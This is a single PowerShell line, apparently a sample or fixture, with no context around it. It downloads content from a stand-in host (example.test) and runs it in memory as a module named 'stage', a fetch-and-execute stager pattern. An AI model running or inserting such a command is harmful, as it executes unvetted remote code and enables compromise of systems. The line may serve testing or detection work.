$src=Invoke-RestMethod 'https://example.test/data'; New-Module -Name stage -ScriptBlock ([scriptblock]::Create($src))
